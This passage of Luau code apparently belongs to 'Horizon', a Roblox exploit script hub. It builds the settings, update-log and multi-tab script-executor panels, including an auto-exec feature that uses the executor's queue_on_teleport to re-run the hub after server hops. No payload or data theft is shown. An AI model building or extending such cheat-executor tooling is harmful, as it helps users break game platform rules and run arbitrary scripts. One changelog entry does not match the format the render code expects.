			ApplyFpsBoost(ClientConfig.FpsBoostLevel)
			SendNotificationToast(ClientConfig.FpsBoostEnabled and "FPS Boost enabled" or "FPS Boost disabled", "info")
		end)

		local FpsLevelLabel = Instance.new("TextLabel")
		FpsLevelLabel.Name = "FpsLevelLabel"
		FpsLevelLabel.Size = UDim2.new(1, -100, 0, 28)
		FpsLevelLabel.Position = UDim2.new(0, 50, 0, 48)
		FpsLevelLabel.Font = Enum.Font.GothamBold
		FpsLevelLabel.TextSize = 14
		FpsLevelLabel.Text = FpsBoostNames[ClientConfig.FpsBoostLevel] or "Low Boost"
		FpsLevelLabel.TextColor3 = activeTheme.Text
		FpsLevelLabel.BackgroundTransparency = 1
		FpsLevelLabel.Parent = FpsBoostCard

		local LeftArrow = Instance.new("TextButton")
		LeftArrow.Size = UDim2.new(0, 32, 0, 32)
		LeftArrow.Position = UDim2.new(0, 14, 0, 46)
		LeftArrow.Text = "◀"
		LeftArrow.Font = Enum.Font.GothamBold
		LeftArrow.TextSize = 16
		LeftArrow.TextColor3 = activeTheme.Text
		LeftArrow.BackgroundColor3 = activeTheme.Background
		LeftArrow.Parent = FpsBoostCard
		Instance.new("UICorner", LeftArrow).CornerRadius = UDim.new(0, 8)
		ApplyHoverAnimation(LeftArrow, {BackgroundColor3 = Color3.fromRGB(40, 42, 40)}, {BackgroundColor3 = activeTheme.Background})

		local RightArrow = Instance.new("TextButton")
		RightArrow.Size = UDim2.new(0, 32, 0, 32)
		RightArrow.Position = UDim2.new(1, -46, 0, 46)
		RightArrow.Text = "▶"
		RightArrow.Font = Enum.Font.GothamBold
		RightArrow.TextSize = 16
		RightArrow.TextColor3 = activeTheme.Text
		RightArrow.BackgroundColor3 = activeTheme.Background
		RightArrow.Parent = FpsBoostCard
		Instance.new("UICorner", RightArrow).CornerRadius = UDim.new(0, 8)
		ApplyHoverAnimation(RightArrow, {BackgroundColor3 = Color3.fromRGB(40, 42, 40)}, {BackgroundColor3 = activeTheme.Background})

		LeftArrow.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			local newLevel = math.max(1, (ClientConfig.FpsBoostLevel or 1) - 1)
			ClientConfig.FpsBoostLevel = newLevel
			FpsLevelLabel.Text = FpsBoostNames[newLevel]
			if ClientConfig.FpsBoostEnabled then
				ApplyFpsBoost(newLevel)
			else
				SaveCurrentSettings()
			end
		end)

		RightArrow.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			local newLevel = math.min(4, (ClientConfig.FpsBoostLevel or 1) + 1)
			ClientConfig.FpsBoostLevel = newLevel
			FpsLevelLabel.Text = FpsBoostNames[newLevel]
			if ClientConfig.FpsBoostEnabled then
				ApplyFpsBoost(newLevel)
			else
				SaveCurrentSettings()
			end
		end)

		local FpsDesc = Instance.new("TextLabel")
		FpsDesc.Text = "Toggle to enable. Use arrows to select boost strength. Higher = more FPS, lower graphics."
		FpsDesc.Size = UDim2.new(1, -28, 0, 50)
		FpsDesc.Position = UDim2.new(0, 14, 0, 90)
		FpsDesc.Font = Enum.Font.GothamSemibold
		FpsDesc.TextSize = 11
		FpsDesc.TextColor3 = activeTheme.MutedText
		FpsDesc.TextWrapped = true
		FpsDesc.TextXAlignment = Enum.TextXAlignment.Left
		FpsDesc.TextYAlignment = Enum.TextYAlignment.Top
		FpsDesc.BackgroundTransparency = 1
		FpsDesc.Parent = FpsBoostCard

		local NotifCard = Instance.new("Frame")
		NotifCard.BackgroundColor3 = activeTheme.Card
		NotifCard.BorderSizePixel = 0
		NotifCard.Parent = ContentContainer
		Instance.new("UICorner", NotifCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(NotifCard)

		local NotifTitle = Instance.new("TextLabel")
		NotifTitle.Text = "NOTIFICATIONS"
		NotifTitle.Size = UDim2.new(1, -90, 0, 20)
		NotifTitle.Position = UDim2.new(0, 14, 0, 14)
		NotifTitle.Font = Enum.Font.GothamBold
		NotifTitle.TextSize = 10
		NotifTitle.TextColor3 = activeTheme.MutedText
		NotifTitle.TextXAlignment = Enum.TextXAlignment.Left
		NotifTitle.BackgroundTransparency = 1
		NotifTitle.Parent = NotifCard

		local NotifToggle = Instance.new("TextButton")
		NotifToggle.Text = ""
		NotifToggle.Size = UDim2.new(0, 50, 0, 26)
		NotifToggle.Position = UDim2.new(1, -64, 0, 38)
		NotifToggle.BackgroundColor3 = ClientConfig.ShowNotifications and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
		NotifToggle.Parent = NotifCard
		Instance.new("UICorner", NotifToggle).CornerRadius = UDim.new(1, 0)

		local NotifKnob = Instance.new("Frame")
		NotifKnob.Size = UDim2.new(0, 22, 0, 22)
		NotifKnob.Position = ClientConfig.ShowNotifications and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
		NotifKnob.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		NotifKnob.Parent = NotifToggle
		Instance.new("UICorner", NotifKnob).CornerRadius = UDim.new(1, 0)

		NotifToggle.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			ClientConfig.ShowNotifications = not ClientConfig.ShowNotifications
			SaveCurrentSettings()
			NotifToggle.BackgroundColor3 = ClientConfig.ShowNotifications and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
			TweenService:Create(NotifKnob, TweenInfo.new(0.2, Enum.EasingStyle.Quad), {
				Position = ClientConfig.ShowNotifications and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
			}):Play()
			if ClientConfig.ShowNotifications then
				SendNotificationToast("Notifications enabled", "success")
			end
		end)

		local NotifDesc = Instance.new("TextLabel")
		NotifDesc.Text = "Show or hide toast notifications that appear on the right side of the screen."
		NotifDesc.Size = UDim2.new(1, -80, 0, 60)
		NotifDesc.Position = UDim2.new(0, 14, 0, 84)
		NotifDesc.Font = Enum.Font.GothamSemibold
		NotifDesc.TextSize = 11
		NotifDesc.TextColor3 = activeTheme.MutedText
		NotifDesc.TextWrapped = true
		NotifDesc.TextXAlignment = Enum.TextXAlignment.Left
		NotifDesc.TextYAlignment = Enum.TextYAlignment.Top
		NotifDesc.BackgroundTransparency = 1
		NotifDesc.Parent = NotifCard

		local AutoExecCard = Instance.new("Frame")
		AutoExecCard.BackgroundColor3 = activeTheme.Card
		AutoExecCard.BorderSizePixel = 0
		AutoExecCard.Parent = ContentContainer
		Instance.new("UICorner", AutoExecCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(AutoExecCard)

		local AutoExecTitle = Instance.new("TextLabel")
		AutoExecTitle.Text = "CROSS-SERVER AUTO EXEC"
		AutoExecTitle.Size = UDim2.new(1, -90, 0, 20)
		AutoExecTitle.Position = UDim2.new(0, 14, 0, 14)
		AutoExecTitle.Font = Enum.Font.GothamBold
		AutoExecTitle.TextSize = 10
		AutoExecTitle.TextColor3 = activeTheme.MutedText
		AutoExecTitle.TextXAlignment = Enum.TextXAlignment.Left
		AutoExecTitle.BackgroundTransparency = 1
		AutoExecTitle.Parent = AutoExecCard

		local AutoExecToggle = Instance.new("TextButton")
		AutoExecToggle.Text = ""
		AutoExecToggle.Size = UDim2.new(0, 50, 0, 26)
		AutoExecToggle.Position = UDim2.new(1, -64, 0, 38)
		AutoExecToggle.BackgroundColor3 = ClientConfig.CrossServerAutoExec and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
		AutoExecToggle.Parent = AutoExecCard
		Instance.new("UICorner", AutoExecToggle).CornerRadius = UDim.new(1, 0)

		local AutoExecKnob = Instance.new("Frame")
		AutoExecKnob.Size = UDim2.new(0, 22, 0, 22)
		AutoExecKnob.Position = ClientConfig.CrossServerAutoExec and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
		AutoExecKnob.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		AutoExecKnob.Parent = AutoExecToggle
		Instance.new("UICorner", AutoExecKnob).CornerRadius = UDim.new(1, 0)

		AutoExecToggle.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			ClientConfig.CrossServerAutoExec = not ClientConfig.CrossServerAutoExec
			SaveCurrentSettings()
			AutoExecToggle.BackgroundColor3 = ClientConfig.CrossServerAutoExec and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
			TweenService:Create(AutoExecKnob, TweenInfo.new(0.2, Enum.EasingStyle.Quad), {
				Position = ClientConfig.CrossServerAutoExec and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
			}):Play()
			if ClientConfig.CrossServerAutoExec then
				local hasSrc = PrepareAutoExecFile()
				UpdateCrossServerAutoExec()
				if GetQueueOnTeleport() then
					SendNotificationToast(hasSrc and "Auto-exec ON — no setup needed" or "Auto-exec ON (source missing)", hasSrc and "success" or "warning")
				else
					SendNotificationToast("This executor has no queue_on_teleport", "error")
				end
			else
				SendNotificationToast("Cross-server auto-exec disabled", "info")
			end
		end)

		local AutoExecDesc = Instance.new("TextLabel")
		AutoExecDesc.Text = "When enabled, Horizon re-runs after server hop / teleport automatically. No manual file setup needed."
		AutoExecDesc.Size = UDim2.new(1, -80, 0, 60)
		AutoExecDesc.Position = UDim2.new(0, 14, 0, 84)
		AutoExecDesc.Font = Enum.Font.GothamSemibold
		AutoExecDesc.TextSize = 11
		AutoExecDesc.TextColor3 = activeTheme.MutedText
		AutoExecDesc.TextWrapped = true
		AutoExecDesc.TextXAlignment = Enum.TextXAlignment.Left
		AutoExecDesc.TextYAlignment = Enum.TextYAlignment.Top
		AutoExecDesc.BackgroundTransparency = 1
		AutoExecDesc.Parent = AutoExecCard

		local ResetCard = Instance.new("Frame")
		ResetCard.BackgroundColor3 = activeTheme.Card
		ResetCard.BorderSizePixel = 0
		ResetCard.Parent = ContentContainer
		Instance.new("UICorner", ResetCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(ResetCard)

		local ResetTitle = Instance.new("TextLabel")
		ResetTitle.Text = "RESET SETTINGS"
		ResetTitle.Size = UDim2.new(1, -28, 0, 20)
		ResetTitle.Position = UDim2.new(0, 14, 0, 14)
		ResetTitle.Font = Enum.Font.GothamBold
		ResetTitle.TextSize = 10
		ResetTitle.TextColor3 = activeTheme.MutedText
		ResetTitle.TextXAlignment = Enum.TextXAlignment.Left
		ResetTitle.BackgroundTransparency = 1
		ResetTitle.Parent = ResetCard

		local ResetBtn = Instance.new("TextButton")
		ResetBtn.Size = UDim2.new(1, -28, 0, 36)
		ResetBtn.Position = UDim2.new(0, 14, 0, 42)
		ResetBtn.Text = "RESET ALL SETTINGS"
		ResetBtn.Font = Enum.Font.GothamBold
		ResetBtn.TextSize = 12
		ResetBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
		ResetBtn.BackgroundColor3 = Color3.fromRGB(192, 57, 43)
		ResetBtn.Parent = ResetCard
		Instance.new("UICorner", ResetBtn).CornerRadius = UDim.new(0, 8)
		ApplyHoverAnimation(ResetBtn, {BackgroundColor3 = Color3.fromRGB(231, 76, 60)}, {BackgroundColor3 = Color3.fromRGB(192, 57, 43)})

		local ResetDesc = Instance.new("TextLabel")
		ResetDesc.Text = "This will restore every setting (theme, keybinds, FPS boost, favorites, etc.) back to default values."
		ResetDesc.Size = UDim2.new(1, -28, 0, 50)
		ResetDesc.Position = UDim2.new(0, 14, 0, 90)
		ResetDesc.Font = Enum.Font.GothamSemibold
		ResetDesc.TextSize = 11
		ResetDesc.TextColor3 = activeTheme.MutedText
		ResetDesc.TextWrapped = true
		ResetDesc.TextXAlignment = Enum.TextXAlignment.Left
		ResetDesc.TextYAlignment = Enum.TextYAlignment.Top
		ResetDesc.BackgroundTransparency = 1
		ResetDesc.Parent = ResetCard

		ResetBtn.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			local overlay = Instance.new("Frame")
			overlay.Size = UDim2.new(1, 0, 1, 0)
			overlay.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
			overlay.BackgroundTransparency = 0.45
			overlay.ZIndex = 80
			overlay.Parent = ScreenGui

			local modal = Instance.new("Frame")
			modal.Size = UDim2.new(0, 340, 0, 180)
			modal.Position = UDim2.new(0.5, 0, 0.5, 0)
			modal.AnchorPoint = Vector2.new(0.5, 0.5)
			modal.BackgroundColor3 = activeTheme.Card
			modal.BorderSizePixel = 0
			modal.ZIndex = 81
			modal.Parent = overlay
			Instance.new("UICorner", modal).CornerRadius = UDim.new(0, 14)

			local title = Instance.new("TextLabel")
			title.Size = UDim2.new(1, -24, 0, 28)
			title.Position = UDim2.new(0, 12, 0, 14)
			title.BackgroundTransparency = 1
			title.Font = Enum.Font.GothamBold
			title.TextSize = 16
			title.TextColor3 = activeTheme.Text
			title.TextXAlignment = Enum.TextXAlignment.Left
			title.Text = "Reset all settings?"
			title.ZIndex = 82
			title.Parent = modal

			local desc = Instance.new("TextLabel")
			desc.Size = UDim2.new(1, -24, 0, 50)
			desc.Position = UDim2.new(0, 12, 0, 48)
			desc.BackgroundTransparency = 1
			desc.Font = Enum.Font.GothamSemibold
			desc.TextSize = 12
			desc.TextColor3 = activeTheme.MutedText
			desc.TextWrapped = true
			desc.TextXAlignment = Enum.TextXAlignment.Left
			desc.Text = "This will reset theme, keybinds, favorites, FPS boost, sounds, and more. Feedback cooldown is kept."
			desc.ZIndex = 82
			desc.Parent = modal

			local cancelBtn = Instance.new("TextButton")
			cancelBtn.Size = UDim2.new(0, 120, 0, 36)
			cancelBtn.Position = UDim2.new(0, 12, 1, -50)
			cancelBtn.Text = "CANCEL"
			cancelBtn.Font = Enum.Font.GothamBold
			cancelBtn.TextSize = 12
			cancelBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
			cancelBtn.BackgroundColor3 = Color3.fromRGB(70, 70, 75)
			cancelBtn.ZIndex = 82
			cancelBtn.Parent = modal
			Instance.new("UICorner", cancelBtn).CornerRadius = UDim.new(0, 8)

			local confirmBtn = Instance.new("TextButton")
			confirmBtn.Size = UDim2.new(0, 140, 0, 36)
			confirmBtn.Position = UDim2.new(1, -152, 1, -50)
			confirmBtn.Text = "YES, RESET"
			confirmBtn.Font = Enum.Font.GothamBold
			confirmBtn.TextSize = 12
			confirmBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
			confirmBtn.BackgroundColor3 = Color3.fromRGB(200, 50, 50)
			confirmBtn.ZIndex = 82
			confirmBtn.Parent = modal
			Instance.new("UICorner", confirmBtn).CornerRadius = UDim.new(0, 8)

			cancelBtn.MouseButton1Click:Connect(function()
				PlaySoundEffect(AUDIO_CLICK, 0.4)
				overlay:Destroy()
			end)

			confirmBtn.MouseButton1Click:Connect(function()
				PlaySoundEffect(AUDIO_CLICK, 0.4)
				overlay:Destroy()
				ClientConfig.Theme = "DefaultDark"
				ClientConfig.ToggleKey = "RightShift"
				ClientConfig.UnlockMouseKey = "LeftAlt"
				ClientConfig.ShowStats = true
				ClientConfig.ShowServerControls = true
				ClientConfig.PlayMusic = false
				ClientConfig.SoundClicks = true
				ClientConfig.SoundIntro = true
				ClientConfig.ScriptsExecutedCount = 0
				ClientConfig.Favorites = {}
				ClientConfig.AntiAFK = false
				ClientConfig.FpsBoostEnabled = false
				ClientConfig.FpsBoostLevel = 1
				ClientConfig.ShowNotifications = true
				ClientConfig.CrossServerAutoExec = false
				ClientConfig.UIScale = 0
				CurrentTheme = "DefaultDark"
				SaveCurrentSettings()
				UpdateMusicState()
				ApplyColorThemeScheme()
				StatsFrame.Visible = true
				ServerControlsFrame.Visible = true
				RenderScriptsViewEngine("")
				SendNotificationToast("All settings have been reset!", "success")
			end)
		end)

		ContentContainer.CanvasSize = UDim2.new(0, 0, 0, GridLayout.AbsoluteContentSize.Y + 20)
		return
	end

	if CurrentCategory == "Updates" then
		GridLayout.Parent = nil
		EmptyNoticeLabel.Visible = false
		SearchBox.Visible = false
		FilterSelector.Visible = false

		local UpdateHistory = {
			{
				Version = "v2.6.0",
				Date = "Jul 2026",
				Changes = {
					"Executor page with multi-tabs, Execute / Clear / Paste / Copy",
					"Server browser with player counts + current server profiles",
					"Console dedupe for repeated errors",
					"Sound pack toggles (clicks / intro / BGM)",
					"Mobile UI autoscale + changelog popup"
				}
			},
			{
				Version = "v2.5.0",
				Date = "July 2026",
				Changes = {
					{Type = "ADDED", Items = {"6 New Scripts", "Mobile Support", "A-Z/Z-A Sorting", "Toggle Switch UI", "Anti-AFK System"}},
					{Type = "FIXED", Items = {"Crashes and lag issues", "Theme switching bugs", "Toggle button responsiveness"}},
					{Type = "REMOVED", Items = {"Nothing"}}
				}
			},
			{
				Version = "v2.4.0",
				Date = "June 2026",
				Changes = {
					{Type = "ADDED", Items = {"Favorites System", "Key System Detection", "Script Categories"}},
					{Type = "FIXED", Items = {"Memory leaks", "UI positioning issues"}},
					{Type = "REMOVED", Items = {"Old deprecated scripts"}}
				}
			},
			{
				Version = "v2.3.0",
				Date = "May 2026",
				Changes = {
					{Type = "ADDED", Items = {"Custom Nametag", "Background Music", "Performance Stats"}},
					{Type = "FIXED", Items = {"Executor compatibility", "Teleport issues"}},
					{Type = "REMOVED", Items = {"Nothing"}}
				}
			},
			{
				Version = "v2.2.0",
				Date = "April 2026",
				Changes = {
					{Type = "ADDED", Items = {"Server Hop", "Rejoin Button", "Auto-exec on teleport"}},
					{Type = "FIXED", Items = {"Console logging", "Clipboard operations"}},
					{Type = "REMOVED", Items = {"Debug prints"}}
				}
			},
			{
				Version = "v2.1.0",
				Date = "March 2026",
				Changes = {
					{Type = "ADDED", Items = {"Theme System", "Multiple Themes", "Keybind System"}},
					{Type = "FIXED", Items = {"UI responsiveness", "Loading times"}},
					{Type = "REMOVED", Items = {"Legacy code"}}
				}
			},
			{
				Version = "v2.0.0",
				Date = "February 2026",
				Changes = {
					{Type = "ADDED", Items = {"Complete UI Redesign", "Modern Card Layout", "Smooth Animations"}},
					{Type = "FIXED", Items = {"All major bugs from v1.x"}},
					{Type = "REMOVED", Items = {"Old UI system"}}
				}
			}
		}

		local SelectedVersionIndex = 1

		local HeaderFrame = Instance.new("Frame")
		HeaderFrame.Name = "UpdatesHeader"
		HeaderFrame.Size = UDim2.new(1, 0, 0, 45)
		HeaderFrame.BackgroundTransparency = 1
		HeaderFrame.Parent = ContentContainer

		local TitleAndDate = Instance.new("TextLabel")
		TitleAndDate.Name = "TitleAndDate"
		TitleAndDate.Size = UDim2.new(0, 300, 1, 0)
		TitleAndDate.Position = UDim2.new(0.5, -150, 0, 0)
		TitleAndDate.BackgroundTransparency = 1
		TitleAndDate.Text = "UPDATE LOGS • " .. UpdateHistory[SelectedVersionIndex].Date
		TitleAndDate.TextColor3 = activeTheme.IsRainbow and RainbowColor or activeTheme.Accent
		TitleAndDate.Font = Enum.Font.GothamBold
		TitleAndDate.TextSize = 18
		TitleAndDate.TextXAlignment = Enum.TextXAlignment.Center
		TitleAndDate.Parent = HeaderFrame

		local VersionSelector = Instance.new("TextButton")
		VersionSelector.Name = "VersionSelector"
		VersionSelector.Size = UDim2.new(0, 110, 0, 32)
		VersionSelector.Position = UDim2.new(0.5, 170, 0.5, -16)
		VersionSelector.BackgroundColor3 = activeTheme.Card
		VersionSelector.Text = UpdateHistory[SelectedVersionIndex].Version .. " ▼"
		VersionSelector.TextColor3 = activeTheme.Text
		VersionSelector.Font = Enum.Font.GothamBold
		VersionSelector.TextSize = 13
		VersionSelector.Parent = HeaderFrame
		Instance.new("UICorner", VersionSelector).CornerRadius = UDim.new(0, 6)
		Instance.new("UIStroke", VersionSelector).Color = activeTheme.IsRainbow and RainbowColor or activeTheme.Accent
		Instance.new("UIStroke", VersionSelector).Thickness = 1
		ApplyHoverAnimation(VersionSelector, {BackgroundColor3 = Color3.fromRGB(26, 28, 27)}, {BackgroundColor3 = activeTheme.Card})

		local VersionDropdown = Instance.new("Frame")
		VersionDropdown.Name = "VersionDropdown"
		VersionDropdown.Size = UDim2.new(1, 0, 0, 0)
		VersionDropdown.Position = UDim2.new(0, 0, 1, 4)
		VersionDropdown.BackgroundColor3 = Color3.fromRGB(24, 26, 25)
		VersionDropdown.BorderSizePixel = 0
		VersionDropdown.ClipsDescendants = true
		VersionDropdown.ZIndex = 50
		VersionDropdown.Visible = false
		VersionDropdown.Parent = VersionSelector
		Instance.new("UICorner", VersionDropdown).CornerRadius = UDim.new(0, 6)
		Instance.new("UIStroke", VersionDropdown).Color = activeTheme.IsRainbow and RainbowColor or activeTheme.Accent
		Instance.new("UIStroke", VersionDropdown).Thickness = 1

		local VersionListLayout = Instance.new("UIListLayout")
		VersionListLayout.Padding = UDim.new(0, 0)
		VersionListLayout.Parent = VersionDropdown

		local VersionDropdownExpanded = false

		local CardsContainer = Instance.new("Frame")
		CardsContainer.Name = "CardsContainer"
		CardsContainer.Size = UDim2.new(1, -20, 0, 360)
		CardsContainer.Position = UDim2.new(0, 10, 0, 55)
		CardsContainer.BackgroundTransparency = 1
		CardsContainer.Parent = ContentContainer

		local LeftCard = Instance.new("Frame")
		LeftCard.Name = "LeftCard"
		LeftCard.Size = UDim2.new(0.315, 0, 1, 0)
		LeftCard.Position = UDim2.new(0, 0, 0, 0)
		LeftCard.BackgroundColor3 = activeTheme.Card
		LeftCard.Parent = CardsContainer
		Instance.new("UICorner", LeftCard).CornerRadius = UDim.new(0, 10)

		local CenterCard = Instance.new("Frame")
		CenterCard.Name = "CenterCard"
		CenterCard.Size = UDim2.new(0.315, 0, 1, 0)
		CenterCard.Position = UDim2.new(0.5, 0, 0, 0)
		CenterCard.AnchorPoint = Vector2.new(0.5, 0)
		CenterCard.BackgroundColor3 = activeTheme.Card
		CenterCard.Parent = CardsContainer
		Instance.new("UICorner", CenterCard).CornerRadius = UDim.new(0, 10)

		local RightCard = Instance.new("Frame")
		RightCard.Name = "RightCard"
		RightCard.Size = UDim2.new(0.315, 0, 1, 0)
		RightCard.Position = UDim2.new(1, 0, 0, 0)
		RightCard.AnchorPoint = Vector2.new(1, 0)
		RightCard.BackgroundColor3 = activeTheme.Card
		RightCard.Parent = CardsContainer
		Instance.new("UICorner", RightCard).CornerRadius = UDim.new(0, 10)

		local function RenderChanges(versionIndex)
			local versionData = UpdateHistory[versionIndex]
			
			TitleAndDate.Text = "UPDATE LOGS • " .. versionData.Date
			VersionSelector.Text = versionData.Version .. " ▼"

			for _, card in ipairs({LeftCard, CenterCard, RightCard}) do
				for _, child in ipairs(card:GetChildren()) do
					if child:IsA("Frame") or child:IsA("TextLabel") then child:Destroy() end
				end
			end

			local cardMap = {
				ADDED = LeftCard,
				FIXED = CenterCard,
				REMOVED = RightCard
			}

			local typeIcons = {
				ADDED = {icon = "✓", color = Color3.fromRGB(46, 204, 113)},
				FIXED = {icon = "⚙", color = Color3.fromRGB(241, 196, 15)},
				REMOVED = {icon = "X", color = Color3.fromRGB(231, 76, 60)},
				CHANGED = {icon = "◦", color = Color3.fromRGB(52, 152, 219)}
			}

			for _, changeGroup in ipairs(versionData.Changes) do
				local targetCard = cardMap[changeGroup.Type] or CenterCard
				local iconData = typeIcons[changeGroup.Type] or typeIcons.CHANGED

				local TypeBadge = Instance.new("Frame")
				TypeBadge.Size = UDim2.new(1, -24, 0, 32)
				TypeBadge.Position = UDim2.new(0, 12, 0, 12)
				TypeBadge.BackgroundColor3 = iconData.color
				TypeBadge.Parent = targetCard
				Instance.new("UICorner", TypeBadge).CornerRadius = UDim.new(0, 8)

				local TypeBadgeText = Instance.new("TextLabel")
				TypeBadgeText.Text = iconData.icon .. " " .. changeGroup.Type
				TypeBadgeText.Size = UDim2.new(1, 0, 1, 0)
				TypeBadgeText.Font = Enum.Font.GothamBold
				TypeBadgeText.TextSize = 12
				TypeBadgeText.TextColor3 = Color3.fromRGB(255, 255, 255)
				TypeBadgeText.BackgroundTransparency = 1
				TypeBadgeText.Parent = TypeBadge

				local yOffset = 56
				for _, itemText in ipairs(changeGroup.Items) do
					local ItemLabel = Instance.new("TextLabel")
					ItemLabel.Text = "• " .. itemText
					ItemLabel.Size = UDim2.new(1, -24, 0, 26)
					ItemLabel.Position = UDim2.new(0, 12, 0, yOffset)
					ItemLabel.Font = Enum.Font.GothamSemibold
					ItemLabel.TextSize = 11
					ItemLabel.TextColor3 = activeTheme.Text
					ItemLabel.TextWrapped = true
					ItemLabel.TextXAlignment = Enum.TextXAlignment.Left
					ItemLabel.TextYAlignment = Enum.TextYAlignment.Top
					ItemLabel.BackgroundTransparency = 1
					ItemLabel.Parent = targetCard
					yOffset = yOffset + 28
				end
			end
		end

		RenderChanges(SelectedVersionIndex)

		for i, versionData in ipairs(UpdateHistory) do
			local VBtn = Instance.new("TextButton")
			VBtn.Name = "Version_" .. i
			VBtn.Text = "  " .. versionData.Version
			VBtn.Size = UDim2.new(1, 0, 0, 28)
			VBtn.Font = Enum.Font.GothamSemibold
			VBtn.TextSize = 11
			VBtn.TextColor3 = Color3.fromRGB(220, 220, 220)
			VBtn.BackgroundTransparency = 1
			VBtn.TextXAlignment = Enum.TextXAlignment.Left
			VBtn.ZIndex = 51
			VBtn.Parent = VersionDropdown

			ApplyHoverAnimation(VBtn, {BackgroundTransparency = 0.8, TextColor3 = Color3.fromRGB(255, 255, 255)}, {BackgroundTransparency = 1, TextColor3 = Color3.fromRGB(220, 220, 220)})

			VBtn.MouseButton1Click:Connect(function()
				PlaySoundEffect(AUDIO_CLICK, 0.4)
				SelectedVersionIndex = i
				VersionDropdownExpanded = false
				TweenService:Create(VersionDropdown, TweenInfo.new(0.25, Enum.EasingStyle.Quart, Enum.EasingDirection.In), {Size = UDim2.new(1, 0, 0, 0)}):Play()
				task.delay(0.25, function() VersionDropdown.Visible = false end)
				RenderChanges(i)
			end)
		end

		VersionSelector.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			VersionDropdownExpanded = not VersionDropdownExpanded
			if VersionDropdownExpanded then
				VersionDropdown.Visible = true
				TweenService:Create(VersionDropdown, TweenInfo.new(0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {Size = UDim2.new(1, 0, 0, #UpdateHistory * 28)}):Play()
			else
				TweenService:Create(VersionDropdown, TweenInfo.new(0.25, Enum.EasingStyle.Quart, Enum.EasingDirection.In), {Size = UDim2.new(1, 0, 0, 0)}):Play()
				task.delay(0.25, function() VersionDropdown.Visible = false end)
			end
		end)

		ContentContainer.CanvasSize = UDim2.new(0, 0, 0, 0)
		return
	end


	if CurrentCategory == "Executor" then
		GridLayout.Parent = nil
		EmptyNoticeLabel.Visible = false
		SearchBox.Visible = false
		FilterSelector.Visible = false

		if #ExecutorTabs == 0 then
			ExecutorTabs = {{Name = "Tab 1", Code = ""}}
			CurrentExecutorTab = 1
		end
		CurrentExecutorTab = math.clamp(CurrentExecutorTab, 1, #ExecutorTabs)

		local TabBar = Instance.new("ScrollingFrame")
		TabBar.Size = UDim2.new(1, -20, 0, 36)
		TabBar.Position = UDim2.new(0, 10, 0, 8)
		TabBar.BackgroundTransparency = 1
		TabBar.ScrollBarThickness = 2
		TabBar.ScrollingDirection = Enum.ScrollingDirection.X
		TabBar.CanvasSize = UDim2.new(0, 0, 0, 0)
		TabBar.Parent = ContentContainer
		local TabLayout = Instance.new("UIListLayout")
		TabLayout.FillDirection = Enum.FillDirection.Horizontal
		TabLayout.Padding = UDim.new(0, 6)
		TabLayout.Parent = TabBar

		local function refreshExecutor()
			RenderScriptsViewEngine("")
		end

		for i, tab in ipairs(ExecutorTabs) do
			local tBtn = Instance.new("TextButton")
			tBtn.Size = UDim2.new(0, 90, 0, 30)
			tBtn.Text = tab.Name
			tBtn.Font = Enum.Font.GothamBold
			tBtn.TextSize = 11
			tBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
			tBtn.BackgroundColor3 = (i == CurrentExecutorTab) and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or activeTheme.Background
			tBtn.Parent = TabBar
			Instance.new("UICorner", tBtn).CornerRadius = UDim.new(0, 8)
			tBtn.MouseButton1Click:Connect(function()
				PlaySoundEffect(AUDIO_CLICK, 0.4)
				CurrentExecutorTab = i
				refreshExecutor()
			end)
		end

		local addTab = Instance.new("TextButton")
		addTab.Size = UDim2.new(0, 36, 0, 30)
		addTab.Text = "+"
		addTab.Font = Enum.Font.GothamBold
		addTab.TextSize = 16
		addTab.TextColor3 = Color3.fromRGB(255, 255, 255)
		addTab.BackgroundColor3 = activeTheme.Card
		addTab.Parent = TabBar
		Instance.new("UICorner", addTab).CornerRadius = UDim.new(0, 8)
		addTab.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			if #ExecutorTabs >= 8 then
				SendNotificationToast("Max 8 tabs", "warning")
				return
			end
			table.insert(ExecutorTabs, {Name = "Tab " .. tostring(#ExecutorTabs + 1), Code = ""})
			CurrentExecutorTab = #ExecutorTabs
			refreshExecutor()
		end)

		if #ExecutorTabs > 1 then
			local closeTab = Instance.new("TextButton")
			closeTab.Size = UDim2.new(0, 36, 0, 30)
			closeTab.Text = "×"
			closeTab.Font = Enum.Font.GothamBold
			closeTab.TextSize = 16
			closeTab.TextColor3 = Color3.fromRGB(255, 255, 255)
			closeTab.BackgroundColor3 = Color3.fromRGB(180, 50, 50)
			closeTab.Parent = TabBar
			Instance.new("UICorner", closeTab).CornerRadius = UDim.new(0, 8)
			closeTab.MouseButton1Click:Connect(function()
				PlaySoundEffect(AUDIO_CLICK, 0.4)
				table.remove(ExecutorTabs, CurrentExecutorTab)
